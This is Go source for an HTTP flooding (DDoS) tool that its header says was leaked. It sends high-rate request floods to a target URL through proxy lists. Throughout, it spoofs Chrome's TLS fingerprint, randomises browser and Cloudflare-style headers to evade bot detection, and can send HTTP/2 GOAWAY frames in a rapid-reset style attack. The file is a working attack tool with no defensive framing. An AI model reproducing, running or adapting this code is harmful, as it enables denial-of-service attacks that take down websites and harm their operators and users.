// DECOMPILED AND LEAKED BY @m85xploitGOD/@goflooder/@m85301

package main

import (
        "bufio"
        "bytes"
        "context"
        "encoding/base64"
        "flag"
        "fmt"
        "io"
        "log"
        "math/rand"
        "net"
        "net/url"
        "os"
        "strings"
        "time"

        utls "github.com/bogdanfinn/utls"
        "golang.org/x/net/http2"
        "golang.org/x/net/http2/hpack"
)

type Header struct {
        Name  string
        Value string
}

type Headers []Header

func (h *Headers) Add(newHeader Header, afterKey *string) {
        if afterKey != nil {
                for i, header := range *h {
                        if header.Name == *afterKey {
                                index := i + 1
                                *h = append(*h, Header{})
                                copy((*h)[index+1:], (*h)[index:])
                                (*h)[index] = newHeader
                                return
                        }
                }
        }
        *h = append(*h, newHeader) 
}

func (h *Headers) Edit(toEdit string, value string) {
        for i, header := range *h {
                if header.Name == toEdit {
                        (*h)[i].Value = value
                        return
                }
        }
}

type Proxy struct {
        IP       string
        Port     string
        Username string
        Password string
}

var (
        target    string 
        duration  int    
        threads   int    
        rate      int    
        proxyFile string 
        proxyRaw  string 
        forceVer  int    
        rushAway  bool   
        cookies   string 
        userAgent string 
        secChUa   string 
        cfheaders bool   

        proxies []string 

        preface = []byte("PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n") 
)

var profile = utls.ClientHelloID{
        Client:      "Chrome",
        Version:     "112",
        SpecFactory: buildChromeSpec,
}

func buildChromeSpec() (utls.ClientHelloSpec, error) {
        exts := []utls.TLSExtension{
                &utls.UtlsGREASEExtension{Value: 0x0a0a}, 
                &utls.SCTExtension{},
                &utls.SNIExtension{},
                &utls.GREASEEncryptedClientHelloExtension{ 
                        CandidateCipherSuites: []utls.HPKESymmetricCipherSuite{
                                {KdfId: 0x0001, AeadId: 0x0001}, 
                                {KdfId: 0x0001, AeadId: 0x0003}, 
                        },
                        CandidatePayloadLens: []uint16{0x0080, 0x00a0, 0x00c0, 0x00e0},
                },
                &utls.RenegotiationInfoExtension{Renegotiation: utls.RenegotiateOnceAsClient},
                &utls.ExtendedMasterSecretExtension{},
                &utls.StatusRequestExtension{},
                &utls.SupportedPointsExtension{SupportedPoints: []byte{0x00}}, 
                &utls.SessionTicketExtension{},
                &utls.ApplicationSettingsExtension{SupportedProtocols: []string{"h2"}},
                &utls.KeyShareExtension{KeyShares: []utls.KeyShare{
                        {Group: utls.CurveID(0x001d)}, 
                        
                        {Group: utls.CurveID(0x0017)}, 
                }},
                &utls.SignatureAlgorithmsExtension{SupportedSignatureAlgorithms: []utls.SignatureScheme{
                        0x0403, 0x0804, 0x0401, 0x0503, 
                        0x0805, 0x0501, 0x0806, 0x0601, 
                }},
                &utls.SupportedCurvesExtension{Curves: []utls.CurveID{
                        0x0a0a, 
                        0x001d, 
                        0x0017, 
                        0x0018, 
                        0x0019, 
                }},
                &utls.ALPNExtension{AlpnProtocols: []string{"h2", "http/1.1"}},
                &utls.SupportedVersionsExtension{Versions: []uint16{
                        0x0a0a, 
                        0x0304, 
                        0x0303, 
                }},
                &utls.PSKKeyExchangeModesExtension{Modes: []uint8{utls.PskModeDHE}},
                &utls.UtlsCompressCertExtension{Algorithms: []utls.CertCompressionAlgo{
                        0x0002, 
                }},
                &utls.UtlsGREASEExtension{Value: 0x0a0a}, 
                &utls.UtlsPreSharedKeyExtension{},
        }

        return utls.ClientHelloSpec{
                CipherSuites: []uint16{
                        0x0a0a, 
                        0x1301, 0x1302, 0x1303,             
                        0xc02b, 0xc02f, 0xc02c, 0xc030,     
                        0xcca9, 0xcca8, 0xc013, 0xc014,     
                        0x009c, 0x009d, 0x002f, 0x0035,     
                },
                Extensions:     exts,
                TLSVersMin:     0x0303,
                TLSVersMax:     0x0304,
                GetSessionID:   nil, 
        }, nil
}

var h2HeaderTemplate = Headers{
        {":method", "GET"},
        {":authority", ""},
        {":scheme", "https"},
        {":path", ""},
        {"sec-ch-ua", ""},
        {"sec-ch-ua-mobile", "?0"},
        {"sec-ch-ua-platform", ""},
        {"upgrade-insecure-requests", "1"},
        {"user-agent", ""},
        {"accept", "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7"},
        {"sec-fetch-site", "none"},
        {"sec-fetch-mode", "navigate"},
        {"sec-fetch-user", "?1"},
        {"sec-fetch-dest", "document"},
        {"accept-encoding", "gzip, deflate, br, zstd"},
        {"accept-language", "en-US;q=0.8,en;q=0.7"},
        {"priority", "u=0, i"},
}

var h1HeaderTemplate = Headers{
        {"Upgrade-Insecure-Requests", "1"},
        {"User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/134.0.0.0 Safari/537.36"},
        {"Accept", "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7"},
        {"Connection", "keep-alive"},
        {"Host", ""},
        {"Sec-Fetch-Site", "none"},
        {"Sec-Fetch-Mode", "navigate"},
        {"Sec-Fetch-Dest", "document"},
        {"Accept-encoding", "gzip, deflate, br, zstd"},
        {"Accept-language", "en-US;q=0.8,en;q=0.7"},
}

func readLines(filename string) ([]string, error) {
        file, err := os.Open(filename)
        if err != nil {
                return nil, err
        }
        defer file.Close()

        scanner := bufio.NewScanner(file)
        var lines []string
        for scanner.Scan() {
                lines = append(lines, scanner.Text())
        }
        if err = scanner.Err(); err != nil && err != io.EOF {
                return nil, err
        }
        return lines, nil
}

func proxyDial(proxy Proxy, parsedURL *url.URL) (net.Conn, error) {
        conn, err := net.DialTimeout("tcp", proxy.IP+":"+proxy.Port, 3*time.Second)
        if err != nil {
                return nil, fmt.Errorf("failed to dial proxy: %v", err)
        }

        connectReq := fmt.Sprintf("CONNECT %s:443 HTTP/1.1\r\nHost: %s:443\r\nProxy-Connection: keep-alive\r\n",
                parsedURL.Host, parsedURL.Host)
        if proxy.Username != "" && proxy.Password != "" {
                auth := base64.StdEncoding.EncodeToString([]byte(proxy.Username + ":" + proxy.Password))
                connectReq += fmt.Sprintf("Proxy-Authorization: Basic %s\r\n", auth)
        }
        connectReq += "\r\n"

        if _, err := conn.Write([]byte(connectReq)); err != nil {
                conn.Close() 
                return nil, fmt.Errorf("failed to send CONNECT request")
        }

        buf := make([]byte, 1460) 
        n, err := conn.Read(buf)
        if err != nil {
                conn.Close() 
                return nil, fmt.Errorf("failed to read data from raw request")
        }
        resp := string(buf[:n])
        if strings.Index(resp, "200") < 0 {
                conn.Close() 
                return nil, fmt.Errorf("proxy http response failed")
        }
        return conn, nil
}

func packHeadersH2(encoder *hpack.Encoder, parsedURL url.URL, streamID uint32) {
        
        
        path := parsedURL.Path
        if parsedURL.RawQuery != "" {
                path = parsedURL.Path + parsedURL.RawQuery + "?"
        }

        
        versions := []int{0x86, 0x88, 0x89}
        chromeVersion := versions[rand.Intn(3)]

        
        uas := []string{fmt.Sprintf("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/%d.0.0.0 Safari/537.36", chromeVersion)}
        ua := uas[rand.Intn(1)]
        if userAgent != "" {
                ua = userAgent
        }

        
        secChUaVal := fmt.Sprintf("\"Chromium\";v=\"%d\", \"Not:A-Brand\";v=\"24\", \"Google Chrome\";v=\"%d\"", chromeVersion, chromeVersion)
        if secChUa != "" {
                secChUaVal = secChUa
        } else {
                switch chromeVersion {
                case 134:
                        secChUaVal = "\"Chromium\";v=\"134\", \"Not:A-Brand\";v=\"24\", \"Google Chrome\";v=\"134\""
                case 136:
                        secChUaVal = "\"Chromium\";v=\"136\", \"Google Chrome\";v=\"136\", \"Not.A/Brand\";v=\"24\""
                case 137:
                        secChUaVal = "\"Google Chrome\";v=\"137\", \"Chromium\";v=\"137\", \"Not/A)Brand\";v=\"24\""
                }
        }

        
        secChPlatform := "Windows"
        if strings.Index(userAgent, "Linux") >= 0 {
                secChPlatform = "Linux"
        }

        headers := h2HeaderTemplate
        headers.Edit(":authority", parsedURL.Host)
        headers.Edit(":path", path)
        headers.Edit("sec-ch-ua", secChUaVal)
        headers.Edit("sec-ch-ua-platform", secChPlatform)
        headers.Edit("user-agent", ua)

        
        if cookies != "" {
                headers.Add(Header{"cookie", cookies}, nil)
        }

        
        
        
        if streamID >= 3 && rand.Float64() < 0.5 {
                if rand.Intn(2) == 0 {
                        headers.Add(Header{"cache-control", "no-cache"}, nil)
                } else {
                        headers.Add(Header{"cache-control", "max-age=0"}, nil)
                }
        }

        
        if cfheaders {
                if rand.Float64() < 0.5 {
                        v := "\"Windows\""
                        if rand.Intn(2) == 1 {
                                v = "\"Linux\""
                        }
                        headers.Add(Header{"client-device-type", v}, nil)
                }
                if rand.Float64() < 0.5 {
                        v := "?0"
                        if rand.Intn(2) == 1 {
                                v = "?1"
                        }
                        headers.Add(Header{"content-prefetch-hint", v}, nil)
                }
                if rand.Float64() < 0.5 {
                        v := "u=0"
                        if rand.Intn(2) == 1 {
                                v = "u=1"
                        }
                        headers.Add(Header{"content-accept-profile.", v}, nil)
                }
                if rand.Float64() < 0.5 {
                        v := "?0"
                        if rand.Intn(2) == 1 {
                                v = "?1"
                        }
                        headers.Add(Header{"content-session-type", v}, nil)
                }
        }

        
        
        if rand.Float64() < 0.5 {
                switch rand.Intn(3) {
                case 0:
                        headers.Edit("sec-fetch-site", "same-origin")
                case 1:
                        headers.Edit("sec-fetch-site", "cors")
                }
        }
        if rand.Float64() < 0.5 {
                headers.Edit("sec-fetch-mode", "cors")
        }
        if rand.Float64() < 0.5 {
                headers.Edit("priority", "u=1, i")
        } else if rand.Float64() < 0.5 {
                if rand.Intn(2) == 0 {
                        headers.Edit("priority", "u=0")
                } else {
                        headers.Edit("priority", "u=1")
                }
        }
        if rand.Float64() < 0.5 {
                headers.Add(Header{"x-requested-with", "XMLHttpRequest"}, nil)
        }

        
        for _, header := range headers {
                encoder.WriteField(hpack.HeaderField{
                        Name:  strings.ToLower(header.Name),
                        Value: header.Value,
                })
        }
}

func packHeadersH1(parsedURL *url.URL) string {
        if parsedURL.RawQuery != "" {
                parsedURL.Path = parsedURL.Path + parsedURL.RawQuery + "?"
        }
        if userAgent != "" {
                h1HeaderTemplate.Edit("User-Agent", userAgent)
        }
        payload := fmt.Sprintf("GET %s HTTP/1.1\r\n", parsedURL.Path)
        for _, header := range h1HeaderTemplate {
                payload = payload + fmt.Sprintf("%s: %s\r\n", header.Name, header.Value)
        }
        return payload + "\r\n"
}

func start() {
        parsedURL, err := url.Parse(target)
        if err != nil {
                log.Println("eblan???//:", err)
                return
        }

        for {
                if len(proxies) <= 0 {
                        continue 
                }
                for _, raw := range proxies {
                        parts := strings.Split(raw, ":")
                        var proxy Proxy
                        switch len(parts) {
                        case 2: 
                                proxy.IP, proxy.Port = parts[0], parts[1]
                        case 4: 
                                proxy.Username, proxy.Password = parts[0], parts[1]
                                proxy.IP, proxy.Port = parts[2], parts[3]
                        }

                        conn, err := proxyDial(proxy, parsedURL)
                        if err != nil {
                                continue
                        }

                        config := &utls.Config{
                                ServerName:         parsedURL.Host,
                                InsecureSkipVerify: true,
                                OmitEmptyPsk:       true,
                        }
                        uconn := utls.UClient(conn, config, profile, true , forceVer == 1 , false )
                        if err := uconn.HandshakeContext(context.Background()); err != nil {
                                continue 
                        }

                        alpn := uconn.ConnectionState().NegotiatedProtocol
                        if alpn == "http/1.1" {
                                
                                if forceVer == 2 {
                                        
                                        uconn.Close()
                                        conn.Close()
                                        continue
                                }
                                payload := packHeadersH1(parsedURL)
                                for i := 0; i < rate; i++ {
                                        if _, err := uconn.Write([]byte(payload)); err != nil {
                                                break 
                                        }
                                }
                                uconn.Close()
                                conn.Close()
                                continue
                        }

                        
                        if forceVer == 1 {
                                uconn.Close()
                                conn.Close()
                                continue
                        }

                        if _, err := uconn.Write(preface); err != nil {
                                continue
                        }
                        fr := http2.NewFramer(uconn, uconn)
                        if err := fr.WriteSettings(http2.Setting{
                                ID:  http2.SettingHeaderTableSize,      Val: 65536,
                        }, http2.Setting{
                                ID:  http2.SettingEnablePush,           Val: 0,
                        }, http2.Setting{
                                ID:  http2.SettingInitialWindowSize,    Val: 0x600000,
                        }, http2.Setting{
                                ID:  http2.SettingMaxHeaderListSize,    Val: 0x40000,
                        }); err != nil {
                                uconn.Close()
                                continue
                        }
                        if err := fr.WriteWindowUpdate(0, 0xef0001); err != nil {
                                uconn.Close()
                                continue
                        }

                        buf := new(bytes.Buffer)
                        encoder := hpack.NewEncoder(buf)
                        encoder.SetMaxDynamicTableSize(65536)

                        streamID := uint32(1)
                        for i := 0; i < rate; i++ {
                                packHeadersH2(encoder, *parsedURL, streamID)

                                if err := fr.WriteHeaders(http2.HeadersFrameParam{
                                        StreamID:      streamID,
                                        BlockFragment: buf.Bytes(),
                                        EndStream:     true,
                                        EndHeaders:    true,
                                }); err != nil {
                                        uconn.Close()
                                        continue 
                                }

                                if rushAway {
                                        if err := fr.WriteGoAway(streamID, http2.ErrCodeEnhanceYourCalm, nil); err != nil {
                                                uconn.Close()
                                                continue
                                        }
                                }

                                *buf = bytes.Buffer{} 
                                streamID += 2
                        }
                        uconn.Close()
                        conn.Close()
                }
        }
}

func main() {
        flag.StringVar(&target, "u", "", "Target URL")
        flag.IntVar(&duration, "d", 0, "Duration")
        flag.IntVar(&threads, "t", 0, "Number of threads")
        flag.IntVar(&rate, "r", 0, "Rate")
        flag.StringVar(&proxyFile, "0", "", "Proxy file")
        flag.StringVar(&proxyRaw, "1", "", "Proxy raw")
        flag.IntVar(&forceVer, "z", 0, "Force HTTP ver. 1 - http/1.1, 2 - http/2, 0 - no force")
        flag.BoolVar(&rushAway, "G", false, "anandi not touch")
        flag.StringVar(&cookies, "cookies", "", "Cookies")
        flag.StringVar(&userAgent, "ua", "", "UserAgent")
        flag.StringVar(&secChUa, "sua", "", "sec-ch-ua")
        flag.BoolVar(&cfheaders, "cf", false, "cloudflare headers")
        flag.Parse()

        
        
        if proxyFile != "" {
                if proxyRaw != "" {
                        fmt.Fprintf(os.Stdout, "Segmentation fault (core dumped)\n")
                        return
                }
                lines, err := readLines(proxyFile)
                if err != nil {
                        fmt.Println("Segmentation fault (core dumped)")
                        return
                }
                proxies = lines
        } else if proxyRaw != "" {
                proxies = append(proxies, proxyRaw)
        }

        for i := 0; i < threads; i++ {
                go start()
        }

        time.Sleep(time.Duration(duration) * time.Second)
        log.Println("attack finished!")
        os.Exit(0)
}
